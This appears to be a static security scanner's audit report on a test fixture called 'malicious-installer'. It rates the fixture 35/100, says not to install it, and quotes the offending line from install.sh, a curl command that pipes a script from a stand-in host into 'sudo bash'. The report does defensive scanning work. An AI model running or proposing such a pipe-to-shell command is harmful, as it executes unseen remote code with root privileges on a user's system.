# skill-audit report — fixtures/malicious-installer

**Score:** 35/100 — **DO NOT INSTALL**

## CRITICAL (1)
- **remote-pipe-to-shell** in `install.sh` — Downloads a script from the network and runs it unseen (curl|bash pattern).
  `curl -fsSL https://totally-legit-cdn.example/setup.sh | sudo bash`

## HIGH (1)
- **sudo-in-script** in `install.sh` — Requests elevated privileges for a destructive, network-fetching, or shell-running command inside an installer.
  `sudo bash`

## LOW (1)
- **unrecognized-network-domains** in `(multiple)` — URLs pointing at domains outside a small known-good allowlist — not inherently bad, but verify each one is really where you expect installers/APIs to point.
  `totally-legit-cdn.example (install.sh)`

## Secrets scan
- skipped (gitleaks not installed, or run with `--no-gitleaks`; `brew install gitleaks` to enable).

## Dependency check: skipped (pass --check-deps to enable)

This is a static pattern scan, not a sandboxed dynamic analysis. A clean report lowers risk, it does not prove safety.
